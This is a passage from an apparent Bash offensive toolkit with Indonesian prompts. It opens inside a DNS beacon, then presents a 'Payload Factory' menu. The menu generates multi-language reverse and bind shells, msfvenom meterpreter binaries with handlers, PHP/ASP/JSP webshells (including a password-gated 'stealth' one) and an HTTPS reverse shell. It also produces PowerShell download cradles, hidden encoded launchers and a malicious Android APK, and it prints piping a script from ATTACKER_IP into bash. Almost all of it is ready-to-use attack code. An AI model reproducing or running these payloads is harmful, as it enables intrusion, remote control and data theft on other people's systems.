    HOST_DATA="\$(hostname -s | base64 -w0 2>/dev/null | cut -c1-20)"
    dig +short @\$C2_DNS "\$HOST_DATA.\$DATA.beacon.local" 2>/dev/null
    sleep 60
done &
DNSEOF
            chmod +x "$dns_beacon"
            echo -e "${YELLOW}=== DNS BEACON ===${NC}"
            cat "$dns_beacon"
            echo ""
            success "DNS beacon: $dns_beacon"
            echo -e "${YELLOW}Jalankan: bash $dns_beacon${NC}"
            echo -e "${YELLOW}Di attacker: tcpdump -i any port 53 -A | grep beacon.local${NC}"
            ;;
    esac
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 11: PAYLOAD FACTORY
# ══════════════════════════════════════════════════════════════
show_hacker_cat11() {
    while true; do
        banner
        header " CAT 11 — PAYLOAD FACTORY (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Revshell Multi     — Multi-format reverse shell generator"
        echo -e "${RED}  2)${NC} Bindshell Multi    — Multi-format bind shell generator"
        echo -e "${RED}  3)${NC} Meterpreter Auto   — Auto-generate meterpreter payload"
        echo -e "${RED}  4)${NC} Webshell Generator — Generate PHP/ASP/JSP webshells"
        echo -e "${RED}  5)${NC} HTTPS Payload      — HTTPS reverse shell payload"
        echo -e "${RED}  6)${NC} PowerShell Payload — PowerShell empire payload"
        echo -e "${RED}  7)${NC} Android Payload    — Generate Android APK payload"
        echo -e "${RED}  8)${NC} Shellcode Generator — Generate shellcode (msfvenom)"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_revshell_multi ;;
            2) run_bindshell_multi ;;
            3) run_meterpreter_auto ;;
            4) run_webshell_generator ;;
            5) run_https_payload ;;
            6) run_powershell_payload ;;
            7) run_android_payload ;;
            8) run_shellcode_generator ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_revshell_multi() {
    banner
    header "REVSHELL MULTI — Reverse Shell Generator (Multi-Format)"
    echo ""
    echo -ne "${GREEN}[→]${NC} LHOST (IP attacker): "
    read -r lhost
    echo -ne "${GREEN}[→]${NC} LPORT: "
    read -r lport
    [[ -z "$lhost" ]] && { warning "Batal"; pause; return; }
    [[ -z "$lport" ]] && lport="4444"

    local out_dir="$BH_DIR/output/payloads/revshell_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    echo ""
    echo -e "${YELLOW}══════ GENERATING REVERSE SHELLS ══════${NC}"
    echo ""

    # Bash
    local bash_pl="bash -i >& /dev/tcp/$lhost/$lport 0>&1"
    echo "$bash_pl" > "$out_dir/rev_bash.sh"
    echo -e "${GREEN}[+]${NC} Bash:      $bash_pl"

    # Python
    local py_pl="python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$lhost\",$lport));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"
    echo "$py_pl" > "$out_dir/rev_python.sh"
    echo -e "${GREEN}[+]${NC} Python:    $py_pl"

    # PHP
    local php_pl="php -r '\$s=fsockopen(\"$lhost\",$lport);exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
    echo "$php_pl" > "$out_dir/rev_php.sh"
    echo -e "${GREEN}[+]${NC} PHP:       $php_pl"

    # Netcat
    local nc_pl="nc -e /bin/sh $lhost $lport"
    echo "$nc_pl" > "$out_dir/rev_nc.sh"
    echo -e "${GREEN}[+]${NC} Netcat:    $nc_pl"

    # Perl
    local perl_pl="perl -e 'use Socket;\$i=\"$lhost\";\$p=$lport;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"
    echo "$perl_pl" > "$out_dir/rev_perl.sh"
    echo -e "${GREEN}[+]${NC} Perl:      $perl_pl"

    # Ruby
    local ruby_pl="ruby -rsocket -e 'c=TCPSocket.new(\"$lhost\",\"$lport\");while(cmd=c.gets);IO.popen(cmd,\"r\"){|io|c.print io.read}end'"
    echo "$ruby_pl" > "$out_dir/rev_ruby.sh"
    echo -e "${GREEN}[+]${NC} Ruby:      $ruby_pl"

    # PowerShell
    local ps_pl="\$client = New-Object System.Net.Sockets.TCPClient('$lhost',$lport);\$stream = \$client.GetStream();[byte[]]\$bytes = 0..65535|%{0};while((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0){;\$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0, \$i);\$sendback = (iex \$data 2>&1 | Out-String );\$sendback2 = \$sendback + 'PS ' + (pwd).Path + '> ';\$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback2);\$stream.Write(\$sendbyte,0,\$sendbyte.Length);\$stream.Flush()};\$client.Close()"
    echo "$ps_pl" > "$out_dir/rev_powershell.ps1"
    local ps_b64=$(echo -n "$ps_pl" | iconv -t UTF-16LE 2>/dev/null | base64 -w0 2>/dev/null)
    echo -e "${GREEN}[+]${NC} PowerShell:    $ps_pl"
    echo ""
    echo -e "${YELLOW}Powershell one-liner (base64):${NC}"
    echo -e "${GREEN}powershell -NoP -NonI -W Hidden -Enc $ps_b64${NC}"

    local nc2_pl="rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $lhost $lport >/tmp/f"
    echo "$nc2_pl" > "$out_dir/rev_nc2.sh"
    echo -e "${GREEN}[+]${NC} Netcat (fifo): $nc2_pl"

    echo ""
    echo -e "${YELLOW}══════ SUMMARY ══════${NC}"
    echo -e "${GREEN}All payloads saved to:${NC} $out_dir/"
    echo ""
    echo -e "${YELLOW}Listener command:${NC}"
    echo -e "${GREEN}  nc -lvnp $lport${NC}"
    echo ""
    echo -e "${YELLOW}Send payload to target:${NC}"
    echo "  curl -s http://ATTACKER_IP/rev_bash.sh | bash"
    echo ""
    echo -e "${YELLOW}Or encode in URL:${NC}"
    echo "  curl \"http://target/index.php?cmd=$(echo -n "$bash_pl" | base64 -w0)\""
    pause
}

run_bindshell_multi() {
    banner
    header "BINDSHELL MULTI — Bind Shell Generator (Multi-Format)"
    echo ""
    echo -ne "${GREEN}[→]${NC} LPORT (port for bind shell): "
    read -r bind_port
    [[ -z "$bind_port" ]] && bind_port="4444"
    [[ "$bind_port" -lt 1 || "$bind_port" -gt 65535 ]] && { warning "Port invalid!"; pause; return; }

    local out_dir="$BH_DIR/output/payloads/bindshell_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    echo ""
    echo -e "${YELLOW}══════ GENERATING BIND SHELLS (port $bind_port) ══════${NC}"
    echo ""

    local bash_bind="rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc -l -p $bind_port >/tmp/f"
    echo "$bash_bind" > "$out_dir/bind_bash.sh"
    echo -e "${GREEN}[+]${NC} Bash (nc):  $bash_bind"

    cat > "$out_dir/bind_python.py" << BINDPY
#!/usr/bin/env python3
import socket, subprocess, os, sys
port = int(sys.argv[1]) if len(sys.argv) > 1 else $bind_port
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('0.0.0.0', port))
s.listen(1)
print(f"[*] Listening on port {port}...")
conn, addr = s.accept()
print(f"[+] Connection from {addr}")
os.dup2(conn.fileno(), 0)
os.dup2(conn.fileno(), 1)
os.dup2(conn.fileno(), 2)
subprocess.call(["/bin/sh", "-i"])
BINDPY
    chmod +x "$out_dir/bind_python.py"
    echo -e "${GREEN}[+]${NC} Python:     python3 $out_dir/bind_python.py"

    local php_bind="php -r '\$s=socket_create(AF_INET,SOCK_STREAM,SOL_TCP);socket_bind(\$s,\"0.0.0.0\",$bind_port);socket_listen(\$s,1);\$c=socket_accept(\$s);while(trim(socket_read(\$c,2048))!==\"exit\"){socket_write(\$c,shell_exec(trim(socket_read(\$c,2048))).\"\\n> \");}socket_close(\$c);socket_close(\$s);'"
    echo "$php_bind" > "$out_dir/bind_php.sh"
    echo -e "${GREEN}[+]${NC} PHP:        $php_bind"

    echo "nc -lvnp $bind_port -e /bin/bash" > "$out_dir/bind_nc.sh"
    echo -e "${GREEN}[+]${NC} Netcat:     nc -lvnp $bind_port -e /bin/bash"

    cat > "$out_dir/bind_powershell.ps1" << BINDPS
\$port = $bind_port
\$listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Any, \$port)
\$listener.Start()
\$client = \$listener.AcceptTcpClient()
\$stream = \$client.GetStream()
\$writer = New-Object System.IO.StreamWriter \$stream
\$reader = New-Object System.IO.StreamReader \$stream
\$writer.WriteLine("Bind shell on port \$port")
\$writer.Flush()
while (\$line = \$reader.ReadLine()) {
    if (\$line -eq "exit") { break }
    \$output = Invoke-Expression \$line 2>&1
    \$writer.WriteLine(\$output)
    \$writer.Flush()
}
\$client.Close()
\$listener.Stop()
BINDPS
    echo -e "${GREEN}[+]${NC} PowerShell: powershell -ExecutionPolicy Bypass -File bind_powershell.ps1"

    echo ""
    echo -e "${YELLOW}══════ SUMMARY ══════${NC}"
    echo -e "${GREEN}All payloads saved to:${NC} $out_dir/"
    echo ""
    echo -e "${YELLOW}Connect to bind shell:${NC}"
    echo -e "${GREEN}  nc -v TARGET_IP $bind_port${NC}"
    pause
}

run_meterpreter_auto() {
    banner
    header "METERPRETER AUTO — Auto-generate Meterpreter Payloads"
    echo ""
    install_if_missing "metasploit-framework"

    echo -ne "${GREEN}[→]${NC} LHOST: "
    read -r m_lhost
    echo -ne "${GREEN}[→]${NC} LPORT: "
    read -r m_lport
    [[ -z "$m_lhost" ]] && { warning "Batal"; pause; return; }
    [[ -z "$m_lport" ]] && m_lport="4444"

    echo ""
    echo -e "${YELLOW}Pilih target OS:${NC}"
    echo "  1) Linux (ELF) — x64"
    echo "  2) Windows (EXE) — x64"
    echo "  3) macOS (MachO) — x64"
    echo "  4) PHP"
    echo "  5) Python"
    echo "  6) ASP (Windows IIS)"
    echo "  7) WAR (Java/Tomcat)"
    echo "  8) All platforms"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r msf_choice

    local out_dir="$BH_DIR/output/payloads/meterpreter_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    if ! command -v msfvenom &>/dev/null; then
        warning "msfvenom tidak tersedia. Generate payload manual..."
        echo ""
        echo -e "${YELLOW}Manual payload generation:${NC}"
        echo "  msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=$m_lhost LPORT=$m_lport -f elf -o $out_dir/shell.elf"
        echo "  msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$m_lhost LPORT=$m_lport -f exe -o $out_dir/shell.exe"
        echo "  msfvenom -p php/meterpreter_reverse_tcp LHOST=$m_lhost LPORT=$m_lport -f raw -o $out_dir/shell.php"
        echo ""
        echo -e "${YELLOW}Listener:${NC}"
        echo "  msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST $m_lhost; set LPORT $m_lport; exploit'"
        pause
        return
    fi

    case $msf_choice in
        1)
            info "Generating Linux ELF meterpreter..."
            msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f elf -o "$out_dir/shell.elf" 2>/dev/null
            success "Created: $out_dir/shell.elf"
            local handler="linux/x64/meterpreter/reverse_tcp"
            ;;
        2)
            info "Generating Windows EXE meterpreter..."
            msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f exe -o "$out_dir/shell.exe" 2>/dev/null
            success "Created: $out_dir/shell.exe"
            local handler="windows/x64/meterpreter/reverse_tcp"
            ;;
        3)
            info "Generating macOS MachO meterpreter..."
            msfvenom -p osx/x64/meterpreter/reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f macho -o "$out_dir/shell.macho" 2>/dev/null
            success "Created: $out_dir/shell.macho"
            local handler="osx/x64/meterpreter/reverse_tcp"
            ;;
        4)
            info "Generating PHP meterpreter..."
            msfvenom -p php/meterpreter_reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f raw -o "$out_dir/shell.php" 2>/dev/null
            success "Created: $out_dir/shell.php"
            local handler="php/meterpreter_reverse_tcp"
            ;;
        5)
            info "Generating Python meterpreter..."
            msfvenom -p python/meterpreter/reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f raw -o "$out_dir/shell.py" 2>/dev/null
            success "Created: $out_dir/shell.py"
            local handler="python/meterpreter/reverse_tcp"
            ;;
        6)
            info "Generating ASP meterpreter..."
            msfvenom -p windows/meterpreter/reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f asp -o "$out_dir/shell.asp" 2>/dev/null
            success "Created: $out_dir/shell.asp"
            local handler="windows/meterpreter/reverse_tcp"
            ;;
        7)
            info "Generating WAR meterpreter..."
            msfvenom -p java/jsp_shell_reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f war -o "$out_dir/shell.war" 2>/dev/null
            success "Created: $out_dir/shell.war"
            local handler="java/jsp_shell_reverse_tcp"
            ;;
        8)
            info "Generating ALL meterpreter payloads..."
            msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f elf -o "$out_dir/shell.elf" 2>/dev/null
            msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f exe -o "$out_dir/shell.exe" 2>/dev/null
            msfvenom -p php/meterpreter_reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f raw -o "$out_dir/shell.php" 2>/dev/null
            msfvenom -p python/meterpreter/reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f raw -o "$out_dir/shell.py" 2>/dev/null
            msfvenom -p windows/meterpreter/reverse_tcp LHOST="$m_lhost" LPORT="$m_lport" -f asp -o "$out_dir/shell.asp" 2>/dev/null
            success "All payloads generated in $out_dir/"
            local handler="multi/meterpreter/reverse_tcp"
            ;;
        *)
            warning "Pilihan gak ada!"
            pause
            return
            ;;
    esac

    echo ""
    echo -e "${YELLOW}══════ METERPRETER HANDLER ══════${NC}"
    echo -e "msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD $handler; set LHOST $m_lhost; set LPORT $m_lport; exploit'"
    echo ""
    echo -e "${YELLOW}Atau simpan sebagai .rc file:${NC}"
    local rc_file="$out_dir/handler.rc"
    cat > "$rc_file" << RCEOF
use exploit/multi/handler
set PAYLOAD $handler
set LHOST $m_lhost
set LPORT $m_lport
set ExitOnSession false
exploit -j
RCEOF
    echo -e "${GREEN}msfconsole -r $rc_file${NC}"
    pause
}

run_webshell_generator() {
    banner
    header "WEBSHELL GENERATOR — PHP/ASP/JSP Webshells"
    echo ""
    echo "  1) PHP Webshell (simple command exec)"
    echo "  2) PHP Webshell (stealth, base64 encoded)"
    echo "  3) ASP Webshell (Windows)"
    echo "  4) JSP Webshell (Java)"
    echo "  5) All of the above"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r ws_choice
    [[ -z "$ws_choice" ]] && { warning "Batal"; pause; return; }

    local out_dir="$BH_DIR/output/payloads/webshells_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"
    echo ""

    case $ws_choice in
        1)
            cat > "$out_dir/shell.php" << 'PHPEOF'
<?php
$cmd = $_REQUEST['cmd'] ?? '';
if ($cmd) {
    echo '<pre>' . shell_exec($cmd) . '</pre>';
}
?>
<form method="post">
<input type="text" name="cmd" size="50" autofocus>
<input type="submit" value="Execute">
</form>
PHPEOF
            success "Created: $out_dir/shell.php"
            echo -e "${YELLOW}Usage: curl -d 'cmd=whoami' http://target/shell.php${NC}"
            ;;
        2)
            local ws_pass="fsociety"
            echo -ne "${GREEN}[→]${NC} Password for webshell (default: fsociety): "
            read -r ws_pass_input
            [[ -n "$ws_pass_input" ]] && ws_pass="$ws_pass_input"
            cat > "$out_dir/shell_stealth.php" << PHPEOF
<?php
\$$(echo 'x') = \$_REQUEST['p'] ?? '';
if (\$$(echo 'x') === '$ws_pass') {
    \$$(echo 'c') = base64_decode(\$_REQUEST['c'] ?? '');
    if (\$$(echo 'c')) {
        echo '<pre>' . shell_exec(\$$(echo 'c')) . '</pre>';
    }
}
?>
PHPEOF
            success "Created: $out_dir/shell_stealth.php"
            echo -e "${YELLOW}Usage: curl 'http://target/shell_stealth.php?p=$ws_pass&c=$(echo -n 'id' | base64)'${NC}"
            ;;
        3)
            cat > "$out_dir/shell.asp" << 'ASPEOF'
<%
Dim cmd
cmd = Request("cmd")
If cmd <> "" Then
    Dim wsh, exec, output
    Set wsh = CreateObject("WScript.Shell")
    Set exec = wsh.Exec(cmd)
    output = exec.StdOut.ReadAll()
    Response.Write("<pre>" & output & "</pre>")
End If
%>
<form method="post">
<input type="text" name="cmd" size="50">
<input type="submit" value="Execute">
</form>
ASPEOF
            success "Created: $out_dir/shell.asp"
            ;;
        4)
            cat > "$out_dir/shell.jsp" << 'JSPEOF'
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    try {
        Process p = Runtime.getRuntime().exec(cmd);
        BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line;
        out.println("<pre>");
        while ((line = br.readLine()) != null) {
            out.println(line);
        }
        out.println("</pre>");
    } catch (Exception e) {
        out.println("Error: " + e.getMessage());
    }
}
%>
<form method="post">
<input type="text" name="cmd" size="50">
<input type="submit" value="Execute">
</form>
JSPEOF
            success "Created: $out_dir/shell.jsp"
            ;;
        5)
            cat > "$out_dir/shell.php" << 'PHPEOF'
<?php
$cmd = $_REQUEST['cmd'] ?? '';
if ($cmd) {
    echo '<pre>' . shell_exec($cmd) . '</pre>';
}
?>
<form method="post">
<input type="text" name="cmd" size="50" autofocus>
<input type="submit" value="Execute">
</form>
PHPEOF
            cat > "$out_dir/shell.asp" << 'ASPEOF'
<%
Dim cmd
cmd = Request("cmd")
If cmd <> "" Then
    Dim wsh, exec, output
    Set wsh = CreateObject("WScript.Shell")
    Set exec = wsh.Exec(cmd)
    output = exec.StdOut.ReadAll()
    Response.Write("<pre>" & output & "</pre>")
End If
%>
<form method="post">
<input type="text" name="cmd" size="50">
<input type="submit" value="Execute">
</form>
ASPEOF
            cat > "$out_dir/shell.jsp" << 'JSPEOF'
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    try {
        Process p = Runtime.getRuntime().exec(cmd);
        BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line;
        out.println("<pre>");
        while ((line = br.readLine()) != null) {
            out.println(line);
        }
        out.println("</pre>");
    } catch (Exception e) {
        out.println("Error: " + e.getMessage());
    }
}
%>
<form method="post">
<input type="text" name="cmd" size="50">
<input type="submit" value="Execute">
</form>
JSPEOF
            success "All webshells created in $out_dir/"
            ;;
    esac
    echo ""
    info "Webshells saved to: $out_dir"
    pause
}

run_https_payload() {
    banner
    header "HTTPS PAYLOAD — SSL/TLS Encrypted Payload Generator"
    echo ""
    echo -ne "${GREEN}[→]${NC} LHOST: "
    read -r ssl_host
    echo -ne "${GREEN}[→]${NC} LPORT: "
    read -r ssl_port
    [[ -z "$ssl_host" ]] && { warning "Batal"; pause; return; }
    [[ -z "$ssl_port" ]] && ssl_port="443"

    local out_dir="$BH_DIR/output/payloads/https_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    echo ""
    echo -e "${YELLOW}1) Generate self-signed SSL certificate${NC}"
    echo -e "${YELLOW}2) Generate Python HTTPS reverse shell${NC}"
    echo -e "${YELLOW}3) Meterpreter HTTPS payload${NC}"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r ssl_choice

    case $ssl_choice in
        1)
            openssl req -x509 -newkey rsa:2048 -keyout "$out_dir/key.pem" -out "$out_dir/cert.pem" -days 365 -nodes -subj "/CN=$ssl_host" 2>/dev/null
            success "SSL certificate created in $out_dir/"
            echo -e "${YELLOW}  Cert: $out_dir/cert.pem${NC}"
            echo -e "${YELLOW}  Key:  $out_dir/key.pem${NC}"
            echo ""
            info "Use for nginx/apache SSL listener"
            ;;
        2)
            cat > "$out_dir/https_revshell.py" << PYEOF
#!/usr/bin/env python3
import socket, subprocess, os, ssl, threading

HOST = '$ssl_host'
PORT = $ssl_port

def handle_client(conn):
    conn.send(b'[BLACKHELIX HTTPS SHELL]\\n> ')
    while True:
        try:
            data = conn.recv(4096).decode().strip()
            if not data or data.lower() == 'exit':
                break
            if data.startswith('cd '):
                os.chdir(data[3:])
                conn.send(b'OK\\n> ')
                continue
            proc = subprocess.run(data, shell=True, capture_output=True, text=True)
            out = proc.stdout + proc.stderr
            if not out: out = 'OK'
            conn.send((out + '\\n> ').encode())
        except:
            break
    conn.close()

if len(os.sys.argv) > 1 and os.sys.argv[1] == 'server':
    ctx = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
    ctx.load_cert_chain(certfile='cert.pem', keyfile='key.pem')
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('0.0.0.0', PORT))
    s.listen(5)
    print(f'[*] HTTPS listener on port {PORT}')
    while True:
        conn, addr = s.accept()
        ssl_conn = ctx.wrap_socket(conn, server_side=True)
        print(f'[+] Connection from {addr}')
        threading.Thread(target=handle_client, args=(ssl_conn,)).start()
else:
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    s = socket.socket()
    ssl_conn = ctx.wrap_socket(s, server_hostname=HOST)
    ssl_conn.connect((HOST, PORT))
    while True:
        data = ssl_conn.recv(4096)
        if not data: break
        cmd = input(data.decode()).strip()
        ssl_conn.send(cmd.encode())
        if cmd.lower() == 'exit': break
        print(ssl_conn.recv(8192).decode())
    ssl_conn.close()
PYEOF
            chmod +x "$out_dir/https_revshell.py"
            success "HTTPS reverse shell: $out_dir/https_revshell.py"
            echo ""
            info "Server (attacker):"
            echo -e "${GREEN}  cd $out_dir && python3 https_revshell.py server${NC}"
            info "Client (target):"
            echo -e "${GREEN}  python3 https_revshell.py${NC}"
            ;;
        3)
            install_if_missing "metasploit-framework"
            if command -v msfvenom &>/dev/null; then
                info "Generating meterpreter HTTPS payload..."
                msfvenom -p windows/x64/meterpreter/reverse_https LHOST="$ssl_host" LPORT="$ssl_port" -f exe -o "$out_dir/meterpreter_https.exe" 2>/dev/null
                msfvenom -p linux/x64/meterpreter/reverse_https LHOST="$ssl_host" LPORT="$ssl_port" -f elf -o "$out_dir/meterpreter_https.elf" 2>/dev/null
                success "HTTPS payloads created in $out_dir/"
                echo ""
                echo -e "${YELLOW}Handler:${NC}"
                echo "msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_https; set LHOST $ssl_host; set LPORT $ssl_port; exploit'"
            else
                warning "msfvenom tidak tersedia"
            fi
            ;;
    esac
    pause
}

run_powershell_payload() {
    banner
    header "POWERSHELL PAYLOAD — PowerShell Empire & Cradle Payloads"
    echo ""
    echo -ne "${GREEN}[→]${NC} LHOST: "
    read -r ps_host
    echo -ne "${GREEN}[→]${NC} LPORT: "
    read -r ps_port
    [[ -z "$ps_host" ]] && { warning "Batal"; pause; return; }
    [[ -z "$ps_port" ]] && ps_port="4444"

    local out_dir="$BH_DIR/output/payloads/powershell_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    echo ""
    echo -e "${YELLOW}1) PowerShell reverse TCP${NC}"
    echo -e "${YELLOW}2) PowerShell encoded command${NC}"
    echo -e "${YELLOW}3) PowerShell download cradle${NC}"
    echo -e "${YELLOW}4) PowerShell Empire launcher${NC}"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r ps_choice

    case $ps_choice in
        1)
            local ps_revshell='$client = New-Object System.Net.Sockets.TCPClient("'$ps_host'",'$ps_port');$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'
            local ps_b64=$(echo -n "$ps_revshell" | iconv -t UTF-16LE 2>/dev/null | base64 -w0 2>/dev/null)
            echo "$ps_revshell" > "$out_dir/revshell.ps1"
            echo ""
            echo -e "${YELLOW}=== PowerShell Reverse Shell ===${NC}"
            echo -e "${GREEN}powershell -NoP -NonI -W Hidden -Enc $ps_b64${NC}"
            echo ""
            echo -e "${YELLOW}Atau jalankan dari file:${NC}"
            echo -e "${GREEN}powershell -ExecutionPolicy Bypass -File $out_dir/revshell.ps1${NC}"
            success "Payload saved to $out_dir/revshell.ps1"
            ;;
        2)
            echo -ne "${GREEN}[→]${NC} Perintah PowerShell yang akan diencode: "
            read -r ps_raw_cmd
            [[ -z "$ps_raw_cmd" ]] && ps_raw_cmd="Write-Host 'BlackHelix Tools RULES!'"
            local ps_encoded=$(echo -n "$ps_raw_cmd" | iconv -t UTF-16LE 2>/dev/null | base64 -w0 2>/dev/null)
            echo ""
            echo -e "${YELLOW}=== Encoded Command ===${NC}"
            echo -e "${GREEN}powershell -Enc $ps_encoded${NC}"
            echo ""
            echo -e "${YELLOW}Decoded:${NC} $ps_raw_cmd"
            echo "$ps_raw_cmd" > "$out_dir/encoded_raw.txt"
            echo "$ps_encoded" > "$out_dir/encoded_b64.txt"
            success "Saved to $out_dir/"
            ;;
        3)
            local web_url="http://$ps_host:$ps_port/ps.ps1"
            echo -e "${YELLOW}=== Download Cradle (IEX) ===${NC}"
            echo -e "${GREEN}IEX (New-Object Net.WebClient).DownloadString('$web_url')${NC}"
            echo ""
            echo -e "${YELLOW}=== Download Cradle (wget bypass) ===${NC}"
            echo -e "${GREEN}powershell -c \"IEX(New-Object Net.WebClient).DownloadString('$web_url')\"${NC}"
            echo ""
            echo -e "${YELLOW}=== Download Cradle (reflection) ===${NC}"
            echo -e "${GREEN}\$wc=New-Object Net.WebClient;\$wc.Headers.Add('User-Agent','Mozilla/5.0');IEX \$wc.DownloadString('$web_url')${NC}"
            echo ""
            echo -e "${YELLOW}=== Start Python server to host script ===${NC}"
            echo -e "${GREEN}python3 -m http.server $ps_port${NC}"
            success "Cradle payloads displayed above"
            ;;
        4)
            cat > "$out_dir/empire_launcher.ps1" << EMPEOF
param(
    [string] \$Server = "$ps_host",
    [int] \$Port = $ps_port
)
\$ErrorActionPreference = "SilentlyContinue"
function Empire-Stage {
    \$Server = "$ps_host"
    \$Port = $ps_port
    try {
        \$client = New-Object System.Net.Sockets.TCPClient(\$Server, \$Port)
        \$stream = \$client.GetStream()
        [byte[]]\$bytes = 0..65535|%{0}
        while((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0) {
            \$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0, \$i)
            try {
                \$sendback = (iex \$data 2>&1 | Out-String)
            } catch {
                \$sendback = \$_.Exception.Message
            }
            \$sendback2 = \$sendback + "PS " + (pwd).Path + "> "
            \$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback2)
            \$stream.Write(\$sendbyte,0,\$sendbyte.Length)
            \$stream.Flush()
        }
        \$client.Close()
    } catch {}
}
Empire-Stage
EMPEOF
            success "Empire launcher: $out_dir/empire_launcher.ps1"
            echo -e "${YELLOW}Jalankan: powershell -ExecutionPolicy Bypass -File $out_dir/empire_launcher.ps1${NC}"
            echo ""
            echo -e "${YELLOW}Atau one-liner:${NC}"
            local b64_empire=$(cat "$out_dir/empire_launcher.ps1" | iconv -t UTF-16LE 2>/dev/null | base64 -w0 2>/dev/null)
            echo -e "${GREEN}powershell -NoP -NonI -W Hidden -Enc $b64_empire${NC}"
            ;;
    esac
    pause
}

run_android_payload() {
    banner
    header "ANDROID PAYLOAD — Generate Android APK Payload"
    echo ""
    echo -ne "${GREEN}[→]${NC} LHOST: "
    read -r android_host
    echo -ne "${GREEN}[→]${NC} LPORT: "
    read -r android_port
    [[ -z "$android_host" ]] && { warning "Batal"; pause; return; }
    [[ -z "$android_port" ]] && android_port="4444"

    local out_dir="$BH_DIR/output/payloads/android_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    echo ""
    echo -e "${YELLOW}1) Generate Android APK (meterpreter)${NC}"
    echo -e "${YELLOW}2) Generate Android APK (bindshell)${NC}"
    echo -e "${YELLOW}3) Create malicious APK with msfvenom${NC}"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r android_choice

    case $android_choice in
        1|3)
            install_if_missing "metasploit-framework"
            if command -v msfvenom &>/dev/null; then
                info "Generating Android meterpreter APK..."
                echo -ne "${GREEN}[→]${NC} Nama APK output (default: FSociety.apk): "
                read -r apk_name
                [[ -z "$apk_name" ]] && apk_name="FSociety.apk"
                msfvenom -p android/meterpreter/reverse_tcp LHOST="$android_host" LPORT="$android_port" -o "$out_dir/$apk_name" 2>/dev/null
                if [[ $? -eq 0 ]]; then
                    success "Android APK created: $out_dir/$apk_name"
                    echo -e "${YELLOW}Size: $(ls -lh "$out_dir/$apk_name" | awk '{print $5}')${NC}"
                else
                    error "Gagal generate APK. Mungkin butuh Android SDK / aapt"
